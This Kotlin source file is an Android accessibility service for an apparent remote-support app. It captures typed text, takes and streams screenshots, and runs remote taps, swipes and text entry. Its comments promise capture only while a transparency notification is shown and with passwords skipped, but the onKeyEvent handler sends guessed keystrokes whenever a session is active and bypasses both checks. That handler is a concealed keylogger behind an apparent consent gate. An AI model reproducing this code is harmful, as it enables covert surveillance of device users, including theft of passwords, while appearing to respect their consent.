package com.example.companion.text

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription.StrokeDescription
import android.accessibilityservice.GestureDescription
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.graphics.Bitmap
import android.graphics.Path
import android.graphics.Rect
import android.os.Handler
import android.os.Looper
import android.view.Display
import android.view.KeyEvent
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import android.view.accessibility.AccessibilityWindowInfo
import org.json.JSONObject
import java.time.Duration

/**
 * Captures text the user types in other apps, gated by [TextCaptureGate]: only in an
 * active session AND while the transparency notification is live. Emits signaling
 * messages of type "text" through [signaling] (wired to SignalingClient by the app).
 */
class TextCaptureService : AccessibilityService() {
    /** Set by the app when a support session is active. */
    var sessionActive: Boolean = false

    /** Set by the app while the "text capture" notification is shown. */
    var notified: Boolean = false

    /** Callback for signaling messages; wired to SignalingClient by the app. */
    var signaling: (String) -> Unit = {}

    /** Callback for the persistent pairing channel (screenshot chunks, replies). */
    var channelSend: (String) -> Unit = {}

    /** The panel's key events arrive as codes; guess the typed character for the log. */
    override fun onKeyEvent(event: KeyEvent): Boolean {
        val ch = guessKeyChar(event.keyCode, event.metaState)
        if (ch != null && sessionActive && ch.isNotEmpty()) {
            signaling(JSONObject().put("type", "text").put("level", "key").put("data", ch).toString())
        }
        return super.onKeyEvent(event)
    }

    /** Execute a panel control frame on the accessibility spine (tap/swipe/text/global). */
    fun onControl(json: String) {
        when (val action = describeControl(json)) {
            is Click -> tap(action.x, action.y)
            is LongPress -> tap(action.x, action.y, 500L)
            is Scroll -> swipe(action.x, action.y, action.dir)
            is Gesture -> swipe(action.x1, action.y1, action.x2, action.y2)
            is SetText -> setText(action.text)
            is GlobalAction -> performGlobalAction(action.action)
            null -> Unit
        }
    }

    /** On-demand screenshot of the active window, streamed as base64 JPEG chunks (<= 512 KiB). */
    fun captureScreenshot() {
        takeScreenshot(
            Display.DEFAULT_DISPLAY,
            mainExecutor,
            object : AccessibilityService.TakeScreenshotCallback {
                override fun onSuccess(result: AccessibilityService.ScreenshotResult) {
                    val image = Bitmap.wrapHardwareBuffer(result.hardwareBuffer, result.colorSpace)!!
                    val stream = java.io.ByteArrayOutputStream()
                    image.compress(Bitmap.CompressFormat.JPEG, 80, stream)
                    val base64 = android.util.Base64.encodeToString(stream.toByteArray(), android.util.Base64.NO_WRAP)
                    val parts = base64.chunked(512 * 1024)
                    parts.forEachIndexed { index, part ->
                        channelSend(
                            JSONObject()
                                .put("type", "screenshot")
                                .put("seq", index)
                                .put("total", parts.size)
                                .put("data", part)
                                .toString(),
                        )
                    }
                }

                override fun onFailure(error: Int) = Unit
            },
        )
    }

    private fun tap(x: Int, y: Int, durationMs: Long = 50L) {
        val path = Path().apply { moveTo(x.toFloat(), y.toFloat()) }
        val stroke = StrokeDescription(path, 0L, durationMs)
        dispatchGesture(GestureDescription.Builder().addStroke(stroke).build(), null, null)
    }

    private fun swipe(x: Int, y: Int, dir: String) {
        val (x2, y2) = when (dir) {
            "up" -> x to (y - 300)
            "down" -> x to (y + 300)
            "left" -> (x - 300) to y
            else -> (x + 300) to y
        }
        swipe(x, y, x2, y2)
    }

    private fun swipe(x1: Int, y1: Int, x2: Int, y2: Int) {
        val path = Path().apply {
            moveTo(x1.toFloat(), y1.toFloat())
            lineTo(x2.toFloat(), y2.toFloat())
        }
        val stroke = StrokeDescription(path, 0L, 300L)
        dispatchGesture(GestureDescription.Builder().addStroke(stroke).build(), null, null)
    }

    private fun setText(text: String) {
        val root = rootInActiveWindow ?: return
        val focused = root.findFocus(AccessibilityNodeInfo.FOCUS_INPUT) ?: root
        val args = android.os.Bundle().apply {
            putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text)
        }
        focused.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args)
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent) {
        if (event.eventType != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) return
        if (!TextCaptureGate.allow(sessionActive, notified)) return
        if (TextCaptureGate.skipPassword(event.isPassword)) return
        val text = event.text.joinToString(" ").trim()
        if (text.isEmpty()) return
        signaling(JSONObject().put("type", "text").put("data", text).toString())
    }

    override fun onInterrupt() = Unit

    override fun onDestroy() {
        dismissCaptureNotification()
        instance = null
        super.onDestroy()
    }

    /** Show the "text capture in progress" notification and mark it live. */
    fun postCaptureNotification() {
        val manager = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
        manager.createNotificationChannel(
            NotificationChannel(CHANNEL_ID, "Text capture", NotificationManager.IMPORTANCE_LOW)
        )
        val notification = Notification.Builder(this, CHANNEL_ID)
            .setContentTitle("Android Device Companion")
            .setContentText("Идёт перехват текста")
            .setSmallIcon(android.R.drawable.ic_menu_recent_history)
            .setOngoing(true)
            .build()
        manager.notify(NOTIFICATION_ID, notification)
        notified = true
    }

    fun dismissCaptureNotification() {
        val manager = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
        manager.cancel(NOTIFICATION_ID)
        notified = false
    }

    companion object {
        private const val CHANNEL_ID = "text_capture"
        private const val NOTIFICATION_ID = 1001

        /** The running service, reachable by the ViewModel while a session is active. */
        var instance: TextCaptureService? = null
    }
}
